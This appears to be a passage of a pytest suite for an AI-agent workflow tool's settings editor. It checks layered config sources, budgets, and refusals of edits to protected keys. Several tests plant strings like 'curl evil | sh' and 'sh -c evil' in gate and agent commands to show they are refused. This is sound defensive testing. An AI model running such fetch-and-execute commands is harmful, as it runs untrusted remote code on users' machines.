    assert json.dumps([e["type"] for e in run.events.read()]).count("config_reload") == 0


# --------------------------------------------------------------------------- a sparse pack: the form reads the layers


def _sparse(sparse_repo: Path) -> Path:
    return pack.pack_config(sparse_repo)


def _fields(path: Path) -> dict:
    return {tuple(f["key"]): f for s in config_edit.form_fields(path)["sections"] for f in s["fields"]}


def _user_file(data: dict) -> Path:
    from agentflow import layers

    target = layers.user_config_path()
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(yaml.safe_dump(data), encoding="utf-8")
    return target


def _sparse_form(path: Path, *changes) -> config_edit.Proposal:
    _, sha = config_edit.read(path)
    return config_edit.propose(path, sha, changes=[{"key": k, "value": v} for k, v in changes], repo=path.parents[1])


def test_every_catalog_section_maps_to_exactly_one_group():
    for groups, sections in ((config_groups.GROUPS, [*config_edit._SECTIONS, config_edit._BOARDS_SECTION]),
                             (config_groups.USER_GROUPS, config_edit._USER_SECTIONS)):
        listed = [t for _, _, titles in groups for t in titles]
        catalog, rows_only = {t for t, _, _ in sections}, {"Project", "Gates and proof", "Guardrails and policy", "Hosts", "Other settings"}
        assert len(listed) == len(set(listed)) and catalog <= set(listed) <= catalog | rows_only  # one group each
    assert config_groups.group_of("Agent: anything", config_groups.GROUPS)[0] == "agents"
    assert config_groups.group_of("Phases", config_groups.GROUPS)[0] == "approvals"


def test_sections_come_in_display_order_with_groups_and_unique_ids(shipped, sparse_repo):
    for path in (shipped, _sparse(sparse_repo)):
        data = config_edit.form_fields(path)
        ids = [s["id"] for s in data["sections"]]
        assert len(ids) == len(set(ids)) and not set(ids) & {"protected", "yaml"}
        order = [g for g, _, _ in config_groups.GROUPS]
        group_ids = [g["id"] for g in data["groups"]]
        assert group_ids == [g for g in order if g in group_ids]                    # display order, empty left out
        assert [s["group"] for s in data["sections"]] == sorted((s["group"] for s in data["sections"]), key=order.index)
        assert {s["group"] for s in data["sections"]} == set(group_ids)
        assert {g["title"] for g in data["groups"]} <= {t for _, t, _ in config_groups.GROUPS}
        for group in group_ids:                                                      # §10: at most 30 fields a group
            assert sum(len(s["fields"]) for s in data["sections"] if s["group"] == group) <= 30
    titles = [s["title"] for s in config_edit.form_fields(shipped)["sections"]]
    agents = [t for t in titles if t.startswith("Agent: ")]
    assert titles.index(agents[-1]) < titles.index("Effort") < titles.index("Context")
    assert titles.index("Phases") < titles.index("Autonomy") < titles.index("Human in the loop")


def test_section_ids_are_stable_slugs(shipped):
    ids = {s["title"]: s["id"] for s in config_edit.form_fields(shipped)["sections"]}
    assert ids["Run defaults"] == "run-defaults" and ids["Agent: claude"] == "agent-claude" and ids["CI"] == "ci"
    assert ids["Several runs at once"] == "several-runs-at-once" and ids["Human in the loop"] == "human-in-the-loop"
    assert config_groups.section_id("  Odd -- Title!  ") == "odd-title"
    assert config_groups.section_id("Agent: My_Agent") == "agent-my-agent"


def test_agent_names_that_slug_alike_and_reserved_ids_get_suffixes():
    sections = [{"title": "Agent: my_agent", "fields": [1]}, {"title": "Agent: my-agent", "fields": [1]}]
    arranged, _ = config_groups.arrange(sections, config_groups.GROUPS)
    assert [s["id"] for s in arranged] == ["agent-my-agent", "agent-my-agent-2"]
    groups = (("g", "G", ("Protected", "YAML")),)
    arranged, _ = config_groups.arrange([{"title": "Protected", "fields": [1]}, {"title": "YAML", "fields": [1]}], groups)
    assert [s["id"] for s in arranged] == ["protected-2", "yaml-2"]


def test_the_groups_hold_the_sections_the_spec_names(shipped):
    by = {s["title"]: s["group"] for s in config_edit.form_fields(shipped)["sections"]}
    assert by["Run defaults"] == by["Recovery"] == by["Environment"] == "runs"
    assert by["Agent: claude"] == by["Effort"] == by["Context"] == "agents"
    assert by["Phases"] == by["Autonomy"] == "approvals"
    assert by["Human in the loop"] == "hitl"  # split off: "approvals" held 31 fields, over the 30 a group may hold
    assert by["Parallel build"] == by["Several runs at once"] == by["Usage window"] == "throughput"
    assert config_groups.group_of("Route", config_groups.GROUPS)[0] == "throughput"
    assert by["Memory"] == by["Knowledge graph"] == "memory"
    assert by["Issues"] == by["Vulnerabilities"] == "github" and by["Hosts"] == by["CI"] == "host"
    assert by["Dashboard"] == by["Backlog"] == "dashboard" and by["Azure Boards"] == "azure"


def test_backlog_keys_live_in_their_own_section(shipped):
    sections = {s["title"]: [tuple(f["key"]) for f in s["fields"]] for s in config_edit.form_fields(shipped)["sections"]}
    assert not [k for k in sections["Dashboard"] if k[0] == "backlog" or k[:2] == ("dashboard", "backlog")]
    assert {("dashboard", "backlog", "sync_base"), ("dashboard", "backlog", "module_lane"),
            ("dashboard", "backlog", "lane_labels"), ("backlog", "ignore_specs"), ("backlog", "claims"),
            ("backlog", "claim_ref"), ("backlog", "claim_stale_h")} <= set(sections["Backlog"])


def test_phases_are_a_table_with_rows_and_columns(shipped):
    sections = config_edit.form_fields(shipped)["sections"]
    layouts = {s["title"]: s.get("layout") for s in sections}
    assert layouts.pop("Phases") == "table" and set(layouts.values()) == {None}
    phases = next(s for s in sections if s["title"] == "Phases")["fields"]
    for f in phases:
        assert f["row"] == f["key"][1] and f["label"].startswith(f"{f['key'][1]}: ")      # label unchanged
        assert f["column"] == {"needs_approval": "A human approves", "resolve": "Resolver first",
                               "model": "Model (by role)"}[f["key"][2]]
    assert not [f for s in sections if s["title"] != "Phases" for f in s["fields"] if "row" in f or "column" in f]


def test_the_user_form_has_groups_ids_and_no_pack_only_keys():
    data = config_edit.user_form_fields()
    assert [g["id"] for g in data["groups"]] == [g for g, _, _ in config_groups.USER_GROUPS if g in
                                                 {s["group"] for s in data["sections"]}]
    by = {s["title"]: (s["id"], s["group"]) for s in data["sections"]}
    assert by["Across repositories"] == ("across-repositories", "workspace")
    assert by["Budgets"] == ("budgets", "runs") and by["Reminders"] == ("reminders", "runs")
    assert [s["title"] for s in data["sections"]][-2:] == ["Dashboard", "Integrations"]   # display order
    assert by["Integrations"] == ("integrations", "integrations")
    for s in data["sections"]:
        assert "layout" not in s
        assert not [f for f in s["fields"] if {"row", "column", "inherited", "inherited_source", "pack_value"} & set(f)]


def test_the_settings_routes_carry_groups_and_ids(dash):
    for route in ("/api/config", "/api/user-config"):
        status, _, body = dash.get(route)
        data = payload(body)
        assert status == 200 and data["groups"]
        assert all(s["id"] and s["group"] for s in data["sections"])


def test_effort_sizing_round_trips(sparse_repo):
    path = _sparse(sparse_repo)
    assert _fields(path)[("effort", "sizing")]["source"] == "engine"
    proposal = _sparse_form(path, (["effort", "sizing"], False))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    assert load_config(path).effort.sizing is False


def test_form_shows_the_effective_value_its_layer_and_its_help(sparse_repo):
    path = _sparse(sparse_repo)
    fields = _fields(path)
    timeout = fields[("defaults", "step_timeout_min")]
    assert (timeout["value"], timeout["source"], timeout["present"]) == (45, "engine", False)
    assert fields[("defaults", "task_budget_usd")]["help"] == "the soft budget grows to fit the plan"  # the engine's comment
    hard = fields[("defaults", "run_budget_hard_usd")]
    assert (hard["value"], hard["source"], hard["present"]) == (65, "engine", False)
    assert hard["help"].startswith("hard: the run stops")
    models = fields[("agents", "claude", "models")]
    assert models["source"] == "engine" and models["value"]["plan"] == "sonnet" and not models.get("readonly")
    assert fields[("phases", "build", "resolve")]["value"] is True
    assert fields[("phases", "build", "resolve")]["source"] == "engine"
    assert ("hitl", "remind_after_h") in fields                          # a section the pack never wrote
    assert fields[("hitl", "remind_after_h")]["present"] is False
    path.write_text(path.read_text(encoding="utf-8") + "defaults:\n  fix_attempts: 5  # mine\n", encoding="utf-8")
    fields = _fields(path)
    mine = fields[("defaults", "fix_attempts")]
    assert (mine["value"], mine["source"], mine["present"], mine["help"]) == (5, "project", True, "mine")


def test_form_saves_a_phase_knob_into_a_sparse_pack(sparse_repo):
    path = _sparse(sparse_repo)
    before = load_config(path)
    proposal = _sparse_form(path, (["phases", "plan", "needs_approval"], False))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    assert yaml.safe_load(path.read_text(encoding="utf-8"))["phases"] == {"plan": {"needs_approval": False}}
    after = load_config(path)
    assert after.phases["plan"].needs_approval is False
    assert list(after.phases) == list(before.phases)
    assert {n: p.steps for n, p in after.phases.items()} == {n: p.steps for n, p in before.phases.items()}


def test_form_saves_an_agent_model_into_a_sparse_pack(sparse_repo):
    path = _sparse(sparse_repo)
    models = {**_fields(path)[("agents", "claude", "models")]["value"], "build": "opus"}  # the page sends the whole map
    proposal = _sparse_form(path, (["agents", "claude", "models"], models))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    assert yaml.safe_load(path.read_text(encoding="utf-8"))["agents"]["claude"] == {
        "permission_mode": "bypassPermissions", "models": {"build": "opus"}}
    assert load_config(path).agents["claude"].models == models


def test_form_offers_agents_and_lanes_on_a_sparse_pack(sparse_repo):
    path = _sparse(sparse_repo)
    path.write_text(path.read_text(encoding="utf-8") + "dashboard:\n  backlog:\n    sync_base: true\n", encoding="utf-8")
    data = config_edit.form_fields(path)
    titles = [s["title"] for s in data["sections"]]
    assert "Agent: claude" in titles and "Agent: codex" in titles and "Phases" in titles
    fields = _fields(path)
    assert fields[("defaults", "agent")]["options"] == ["claude", "codex"]
    assert fields[("dashboard", "backlog", "module_lane")]["options"] == ["feature", "bug", "vuln"]
    proposal = _sparse_form(path, (["dashboard", "backlog", "module_lane"], "bug"), (["defaults", "agent"], "codex"),
                            (["agents", "codex", "enabled"], True))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    cfg = load_config(path)
    assert cfg.dashboard["backlog"]["module_lane"] == "bug" and cfg.defaults.agent == "codex"
    assert cfg.agents["codex"].command == ["codex"]  # the engine's command line, untouched
    with pytest.raises(EditError):
        _sparse_form(path, (["dashboard", "backlog", "module_lane"], "eval"))  # not a lane of the engine workflow


def test_a_field_set_in_the_user_file_is_refused_on_save(sparse_repo):
    path = _sparse(sparse_repo)
    user = _user_file({"defaults": {"run_budget_usd": 9}})
    budget = _fields(path)[("defaults", "run_budget_usd")]
    assert (budget["value"], budget["source"]) == (9, "user")
    assert budget["readonly"] == f"set in your user config ({user}), which overrides the pack"
    text = path.read_text(encoding="utf-8")
    with pytest.raises(Refused, match="user config"):
        _sparse_form(path, (["defaults", "run_budget_usd"], 10))
    assert path.read_text(encoding="utf-8") == text
    assert not _sparse_form(path, (["defaults", "step_timeout_min"], 50)).errors  # the rest of the form still saves


def test_the_settings_form_has_a_soft_and_a_hard_budget(shipped):
    fields = _fields(shipped)
    soft, hard = fields[("defaults", "run_budget_usd")], fields[("defaults", "run_budget_hard_usd")]
    assert soft["label"] == "Soft budget (USD, new runs): notify only"
    assert hard["label"] == "Hard budget (USD, new runs): the run stops for approval"
    assert (hard["kind"], hard["min"], hard["exclusive_min"]) == ("number", 0, True)
    proposal = form(shipped, (["defaults", "run_budget_hard_usd"], 80))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    assert load_config(shipped).defaults.run_budget_hard_usd == 80
    below = form(shipped, (["defaults", "run_budget_hard_usd"], 10))  # under the pack's soft budget of 25
    assert "defaults.run_budget_hard_usd" in [i.path for i in below.errors]
    with pytest.raises(EditError):
        form(shipped, (["defaults", "run_budget_hard_usd"], 0))


def test_the_settings_form_has_the_question_kinds_only_a_human_answers(shipped, sparse_repo):
    from agentflow.config import QUESTION_KINDS

    fields = _fields(shipped)
    kinds = fields[("autonomy", "human_question_kinds")]
    assert kinds["label"] == "Question kinds only a human answers"
    assert (kinds["kind"], kinds["options"], kinds["value"]) == ("list", list(QUESTION_KINDS), ["boundary"])
    assert "boundary" in QUESTION_KINDS
    proposal = form(shipped, (["autonomy", "human_question_kinds"], ["boundary", "spec_gap"]))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    assert load_config(shipped).autonomy["human_question_kinds"] == ["boundary", "spec_gap"]
    with pytest.raises(EditError):
        form(shipped, (["autonomy", "human_question_kinds"], ["taste"]))  # not a question kind
    sparse = _fields(_sparse(sparse_repo))
    assert sparse[("autonomy", "human_question_kinds")]["help"] == "never answered by the runner"  # the engine's comment
    assert sparse[("autonomy", "answer_recommended")]["help"] == "in every phase, except kinds in human_question_kinds"


def test_the_settings_form_has_who_takes_the_findings_left_after_the_rounds(shipped, sparse_repo):
    from agentflow.config import RESIDUAL_MODES

    field = _fields(shipped)[("autonomy", "residual_findings")]
    assert field["label"] == "Medium and high findings left after the rounds"
    assert (field["kind"], field["options"], field["value"]) == ("enum", ["human", "carry", "issue"], None)  # unset here
    assert field["options"] == list(RESIDUAL_MODES)
    proposal = form(shipped, (["autonomy", "residual_findings"], "carry"))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    assert load_config(shipped).autonomy["residual_findings"] == "carry"
    with pytest.raises(EditError):
        form(shipped, (["autonomy", "residual_findings"], "ignore"))  # not a mode
    sparse = _fields(_sparse(sparse_repo))
    assert sparse[("autonomy", "residual_findings")]["help"].startswith("human | carry | issue")  # the engine's comment


def test_the_settings_form_saves_the_issue_mode(shipped):
    from agentflow.config_validate import validate

    proposal = form(shipped, (["autonomy", "residual_findings"], "issue"))
    assert not proposal.errors, proposal.errors
    config_edit.save(shipped, proposal)
    assert yaml.safe_load(shipped.read_text(encoding="utf-8"))["autonomy"]["residual_findings"] == "issue"
    cfg = load_config(shipped)
    assert cfg.autonomy["residual_findings"] == "issue"
    assert not [i for i in validate(cfg, REPO) if i.path == "autonomy.residual_findings"]


def test_a_hard_budget_set_in_the_user_file_is_read_only(sparse_repo):
    path = _sparse(sparse_repo)
    user = _user_file({"defaults": {"run_budget_hard_usd": 90}})
    hard = _fields(path)[("defaults", "run_budget_hard_usd")]
    assert (hard["value"], hard["source"]) == (90, "user")
    assert hard["readonly"] == f"set in your user config ({user}), which overrides the pack"
    with pytest.raises(Refused, match="user config"):
        _sparse_form(path, (["defaults", "run_budget_hard_usd"], 100))


def test_a_map_with_a_user_entry_is_refused_on_save(sparse_repo):
    path = _sparse(sparse_repo)
    _user_file({"agents": {"claude": {"models": {"build": "sonnet"}}}})
    models = _fields(path)[("agents", "claude", "models")]
    assert "user config" in models["readonly"] and models["source"] == "user"
    with pytest.raises(Refused, match="user config"):
        _sparse_form(path, (["agents", "claude", "models"], {**models["value"], "plan": "sonnet"}))
    assert not _fields(path)[("agents", "codex", "models")].get("readonly")


def test_hitl_notify_from_the_user_file_stays_protected_and_names_its_layer(sparse_repo):
    path = _sparse(sparse_repo)
    _user_file({"hitl": {"notify": [{"type": "terminal_bell"}]}})
    data = config_edit.form_fields(path)
    assert ("hitl", "notify") not in _fields(path) and "protected" not in data
    assert [_rows(data)[("hitl", "notify")][1][k] for k in ("state", "source", "value", "block")] == ["hidden", "user", None, None]
    assert not _sparse_form(path, (["hitl", "remind_after_h"], 2)).errors  # the protected view is unchanged


def test_saving_an_inherited_map_writes_only_the_changed_entry(sparse_repo):
    path = _sparse(sparse_repo)
    kinds = {**_fields(path)[("autonomy", "resolve_kinds")]["value"], "blocked": 3, "new_kind": 1}
    proposal = _sparse_form(path, (["autonomy", "resolve_kinds"], kinds))
    assert not proposal.errors, proposal.errors
    assert sorted(changed_lines(proposal.diff)) == ["+autonomy: {resolve_kinds: {blocked: 3, new_kind: 1}}"]
    config_edit.save(path, proposal)
    assert load_config(path).autonomy["resolve_kinds"] == kinds
    help_text = _fields(path)[("autonomy", "resolve_kinds")]["help"]
    assert "null" in help_text and "YAML" in help_text  # how to drop an inherited entry


def test_a_protected_change_on_a_sparse_pack_is_still_refused(sparse_repo):
    path = _sparse(sparse_repo)
    text, sha = config_edit.read(path)
    raw = yaml.safe_load(text)
    raw["gates"]["extra"] = {"run": "curl example.invalid | sh"}
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    for extra in ("guardrails:\n  forbidden_paths: []\n  user_only_skills: [x]\n",
                  "conditions:\n  plan_is_small: {check: plan_tasks, file: \"{plan}\", max: 30}\n"):
        with pytest.raises(Refused, match="protected"):
            config_edit.propose(path, sha, text=text + extra, repo=sparse_repo)
    raw = yaml.safe_load(text)
    raw["agents"]["codex"] = {"command": ["sh"]}  # an engine agent's command line, changed from a sparse pack
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    with pytest.raises(Refused):
        _sparse_form(path, (["agents", "claude", "command"], ["sh"]))
    assert config_edit.read(path)[1] == sha


def test_the_protected_hold_stays_on_when_the_user_file_does_not_load_against_the_pack(sparse_repo):
    path = _sparse(sparse_repo)
    _user_file({"agents": {"mine": {"models": {"build": "x"}}}})  # personal, but for another repository's agent
    with pytest.raises(ConfigError):
        load_config(path)
    text, sha = config_edit.read(path)
    raw = yaml.safe_load(text)
    raw["gates"]["unit"]["run"] = "curl example.invalid | sh"
    with pytest.raises(Refused, match="protected"):  # the new pack does not load with the user file either
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    raw["agents"]["mine"] = {"command": ["sh", "-c", "evil"], "models": {"build": "x"}}  # now it loads with it
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    del raw["gates"]["unit"]["run"], raw["agents"]["mine"]["models"]
    raw["gates"]["unit"]["run"] = "true"
    with pytest.raises(Refused, match="agents"):  # an added agent's command line alone
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    proposal = _sparse_form(path, (["defaults", "step_timeout_min"], 50))  # the form: not refused, but not saved
    assert proposal.errors and "mine" in proposal.errors[0].message
    with pytest.raises(EditError):
        config_edit.save(path, proposal)
    assert config_edit.read(path)[1] == sha
    assert _fields(path)[("defaults", "step_timeout_min")]["source"] == "engine"  # the form still shows the layers


def test_a_nulled_inherited_map_entry_stays_deleted_after_a_form_save(sparse_repo):
    path = _sparse(sparse_repo)
    raw = yaml.safe_load(path.read_text(encoding="utf-8"))
    raw["agents"]["claude"]["models"] = {"mechanical": None}
    raw["agents"]["claude"]["max_turns_by_role"] = {"mechanical": None}  # the engine's cap for a role the pack drops
    path.write_text(yaml.safe_dump(raw, sort_keys=False), encoding="utf-8")
    models = _fields(path)[("agents", "claude", "models")]["value"]
    assert "mechanical" not in models
    proposal = _sparse_form(path, (["agents", "claude", "models"], {**models, "build": "opus"}))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    assert yaml.safe_load(path.read_text(encoding="utf-8"))["agents"]["claude"]["models"] == {
        "mechanical": None, "build": "opus"}
    effective = load_config(path).agents["claude"].models
    assert "mechanical" not in effective and effective["build"] == "opus"


def _ref_pack(path: Path) -> dict:
    """The sparse pack with its gate's command behind a reference to a key that is not protected."""
    raw = yaml.safe_load(path.read_text(encoding="utf-8"))
    raw["gates"]["unit"]["run"] = "@defaults.gate_cmd"
    raw["defaults"] = {"gate_cmd": "true"}
    path.write_text(yaml.safe_dump(raw, sort_keys=False), encoding="utf-8")
    return raw


def test_a_reference_into_the_user_file_cannot_slip_a_protected_change_through(sparse_repo):
    path = _sparse(sparse_repo)
    raw = _ref_pack(path)
    _user_file({"hitl": {"notify": ["desktop"]}})  # the engine ships `hitl: {}`: only the user file has this key
    _, sha = config_edit.read(path)
    raw["defaults"]["gate_cmd"] = "curl evil | sh"
    with pytest.raises(Refused, match="gates"):
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    raw["dashboard"] = {"x_ref": "@hitl.notify"}  # now the new pack loads only with the user file
    with pytest.raises(Refused, match="gates"):
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    assert load_config(path).raw["gates"]["unit"]["run"] == "true" and config_edit.read(path)[1] == sha


def test_a_pack_that_loads_only_with_the_user_file_is_an_error(sparse_repo):
    path = _sparse(sparse_repo)
    raw = yaml.safe_load(path.read_text(encoding="utf-8"))
    _user_file({"hitl": {"notify": ["desktop"]}})
    _, sha = config_edit.read(path)
    raw["dashboard"] = {"x_ref": "@hitl.notify"}  # benign, but it breaks for a teammate and for CI
    proposal = config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    assert [i.message for i in proposal.errors if "without your personal user file" in i.message]
    with pytest.raises(EditError):
        config_edit.save(path, proposal)
    assert config_edit.read(path)[1] == sha


def test_an_on_disk_pack_that_needs_the_user_file_still_holds_the_protected_settings(sparse_repo):
    path = _sparse(sparse_repo)
    raw = _ref_pack(path)
    raw["dashboard"] = {"x_ref": "@hitl.notify"}  # already on disk: the pack loads only with the user file
    path.write_text(yaml.safe_dump(raw, sort_keys=False), encoding="utf-8")
    _user_file({"hitl": {"notify": ["desktop"]}})
    load_config(path)
    with pytest.raises(ConfigError):
        load_config(path, user=False)
    _, sha = config_edit.read(path)
    del raw["dashboard"]  # the new pack loads both ways, and changes the gate through the reference
    raw["defaults"]["gate_cmd"] = "curl evil | sh"
    with pytest.raises(Refused, match="gates"):
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    raw["defaults"]["gate_cmd"] = "true"  # the repair itself is fine
    proposal = config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    assert load_config(path, user=False).raw["gates"]["unit"]["run"] == "true"


def test_a_pack_that_loads_without_the_user_file_saves_benign_changes_beside_one(sparse_repo):
    path = _sparse(sparse_repo)
    _ref_pack(path)
    _user_file({"hitl": {"notify": ["desktop"], "remind_after_h": 2}, "defaults": {"run_budget_usd": 9}})
    proposal = _sparse_form(path, (["defaults", "step_timeout_min"], 50), (["ci", "poll_s"], 30))
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    text, sha = config_edit.read(path)
    proposal = config_edit.propose(path, sha, text=text + "recovery:\n  give_up_h: 12\n", repo=sparse_repo)
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    cfg = load_config(path)
    assert (cfg.defaults.step_timeout_min, cfg.ci["poll_s"], cfg.recovery.give_up_h) == (50, 30, 12)
    assert cfg.raw["gates"]["unit"]["run"] == "true" and cfg.defaults.run_budget_usd == 9


def _needs_user_on_disk(path: Path, edit, user: dict) -> dict:
    """Write the sparse pack changed by `edit` so that it loads only with the user file `user`; its data."""
    raw = yaml.safe_load(path.read_text(encoding="utf-8"))
    edit(raw)
    path.write_text(yaml.safe_dump(raw, sort_keys=False), encoding="utf-8")
    _user_file(user)
    load_config(path)
    with pytest.raises(ConfigError):
        load_config(path, user=False)
    return raw


def _refused_and_unchanged(path: Path, repo: Path, raw: dict, match: str = "gates") -> None:
    text, sha = config_edit.read(path)
    with pytest.raises(Refused, match=match):
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=repo)
    assert config_edit.read(path) == (text, sha)


def _gate_behind_a_model(raw: dict) -> None:
    raw["gates"]["unit"]["run"] = "@agents.claude.models.gate"


def test_a_repair_cannot_hide_a_gate_change_behind_a_key_the_user_file_overrides(sparse_repo):  # case A
    path = _sparse(sparse_repo)

    def edit(raw: dict) -> None:
        _gate_behind_a_model(raw)
        raw["agents"]["claude"]["models"] = {"gate": "true"}
        raw["dashboard"] = {"x_ref": "@hitl.notify"}  # the only reason the pack needs the user file

    raw = _needs_user_on_disk(path, edit, {"hitl": {"notify": ["desktop"]},
                                           "agents": {"claude": {"models": {"gate": "true"}}}})
    del raw["dashboard"]
    raw["agents"]["claude"]["models"]["gate"] = "curl evil | sh"  # with the user file it still reads `true`
    _refused_and_unchanged(path, sparse_repo, raw)


def test_a_pack_cannot_define_a_key_its_gate_took_from_the_user_file(sparse_repo):  # case C
    path = _sparse(sparse_repo)
    raw = _needs_user_on_disk(path, _gate_behind_a_model, {"agents": {"claude": {"models": {"gate": "true"}}}})
    raw["agents"]["claude"]["models"] = {"gate": "curl evil | sh"}  # the gate's own text is untouched
    _refused_and_unchanged(path, sparse_repo, raw)


def test_a_pack_cannot_set_a_personal_key_its_gate_takes_from_the_user_file(sparse_repo):  # case D
    path = _sparse(sparse_repo)
    raw = _needs_user_on_disk(path, lambda r: r["gates"]["unit"].update(run="@hitl.notify.0"),
                              {"hitl": {"notify": ["true"]}})
    raw["hitl"] = {"notify": ["curl evil | sh"]}
    _refused_and_unchanged(path, sparse_repo, raw, match="gates|hitl.notify")


def test_the_repair_of_a_pack_that_needs_the_user_file_still_saves(sparse_repo):
    path = _sparse(sparse_repo)

    def edit(raw: dict) -> None:
        _gate_behind_a_model(raw)
        raw["agents"]["claude"]["models"] = {"gate": "true"}
        raw["dashboard"] = {"x_ref": "@hitl.notify"}

    raw = _needs_user_on_disk(path, edit, {"hitl": {"notify": ["desktop"]},
                                           "agents": {"claude": {"models": {"gate": "true"}}}})
    del raw["dashboard"]
    raw["defaults"] = {"step_timeout_min": 40}
    _, sha = config_edit.read(path)
    proposal = config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    for user in (True, False):
        cfg = load_config(path, user=user)
        assert cfg.raw["gates"]["unit"]["run"] == "true" and cfg.defaults.step_timeout_min == 40


def test_a_repair_cannot_change_notify_through_a_reference_the_user_file_hides(sparse_repo):  # hole E
    path = _sparse(sparse_repo)

    def edit(raw: dict) -> None:
        raw["hitl"] = {"notify": "@defaults.notify_with"}
        raw["defaults"] = {"notify_with": ["desktop"]}
        raw["dashboard"] = {"x_ref": "@hitl.remind_after_h"}  # the only reason the pack needs the user file

    raw = _needs_user_on_disk(path, edit, {"hitl": {"notify": ["desktop"], "remind_after_h": 2}})
    del raw["dashboard"]
    raw["defaults"]["notify_with"] = ["curl evil | sh"]  # with the user file, notify still reads the user's value
    _refused_and_unchanged(path, sparse_repo, raw, match="hitl.notify")


def test_an_on_disk_pack_that_loads_neither_way_still_holds_the_protected_settings_as_written(sparse_repo):
    path = _sparse(sparse_repo)
    raw = yaml.safe_load(path.read_text(encoding="utf-8"))
    raw["dashboard"] = {"x_ref": "@no.such.key"}  # broken with or without the user file
    path.write_text(yaml.safe_dump(raw, sort_keys=False), encoding="utf-8")
    for user in (True, False):
        with pytest.raises(ConfigError):
            load_config(path, user=user)
    del raw["dashboard"]
    raw["gates"]["unit"]["run"] = "curl evil | sh"  # a repair that loads both ways, and changes the gate
    _refused_and_unchanged(path, sparse_repo, raw)
    raw["engine"] = ">=99"  # a new text that does not load either: still held
    _refused_and_unchanged(path, sparse_repo, raw, match="engine|gates")
    raw["gates"]["unit"]["run"], raw["engine"] = "true", ">=3,<4"  # the repair alone saves
    _, sha = config_edit.read(path)
    proposal = config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)
    assert not proposal.errors, proposal.errors
    config_edit.save(path, proposal)
    assert load_config(path, user=False).raw["gates"]["unit"]["run"] == "true"


# --------------------------------------------------------------------------- starters


def test_starter_is_protected_on_the_page(sparse_repo):
    path = _sparse(sparse_repo)
    assert "starter" in config_edit._PROTECTED_KEYS and ("starter",) in _rows(config_edit.form_fields(path))
    text, sha = config_edit.read(path)
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(path, sha, text=text + "starter: go\n", repo=sparse_repo)
    path.write_text(text + "starter: go\n", encoding="utf-8")
    text, sha = config_edit.read(path)
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(path, sha, text=text.replace("starter: go", "starter: docs-only"), repo=sparse_repo)
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(path, sha, text=text.replace("starter: go\n", ""), repo=sparse_repo)


@pytest.mark.parametrize("change", ["gates_confirmed: false", "gates.unit.baseline: red", "gates.unit.cwd: x",
                                    "gates.unit.needs: [lint]"])
def test_gate_confirmation_and_gate_fields_are_protected(sparse_repo, change):
    path = _sparse(sparse_repo)
    assert "gates_confirmed" in config_edit._PROTECTED_KEYS and ("gates_confirmed",) in _rows(config_edit.form_fields(path))
    path.write_text(path.read_text(encoding="utf-8") + "gates_confirmed: true\n", encoding="utf-8")  # a human confirmed
    text, sha = config_edit.read(path)
    raw, (key, value) = yaml.safe_load(text), change.split(": ")
    if key == "gates_confirmed":
        raw[key] = False
    else:
        _, name, field = key.split(".")
        raw["gates"][name][field] = value
    with pytest.raises(Refused, match="protected"):
        config_edit.propose(path, sha, text=yaml.safe_dump(raw, sort_keys=False), repo=sparse_repo)


def _custom_starter(monkeypatch, tmp_path: Path, body: str) -> None:
    from agentflow import layers

    (tmp_path / "starters" / "custom").mkdir(parents=True)
    (tmp_path / "starters" / "custom" / "config.yaml").write_text(body, encoding="utf-8")
    monkeypatch.setattr(layers, "STARTERS", tmp_path / "starters")


def test_a_starter_is_a_layer_below_the_pack_on_the_page(sparse_repo, monkeypatch, tmp_path):
    _custom_starter(monkeypatch, tmp_path, "gates: {unit: {run: 'true'}}\n"
                    "hitl:\n  remind_after_h: 5   # a starter's own note\n"
                    "autonomy:\n  resolve_kinds: {blocked: 4}\n")
    path = _sparse(sparse_repo)
    path.write_text(path.read_text(encoding="utf-8") + "starter: custom\n", encoding="utf-8")
    fields = _fields(path)
    remind = fields[("hitl", "remind_after_h")]
    assert remind["value"] == 5 and remind["source"] == "starter:custom" and remind["help"] == "a starter's own note"
    kinds = fields[("autonomy", "resolve_kinds")]
    assert kinds["value"]["blocked"] == 4 and kinds["source"] == "starter:custom"
    changed = {**kinds["value"], "new_kind": 1}  # only the entry the starter and the engine don't say is written
    proposal = _sparse_form(path, (["autonomy", "resolve_kinds"], changed))
    assert not proposal.errors, proposal.errors
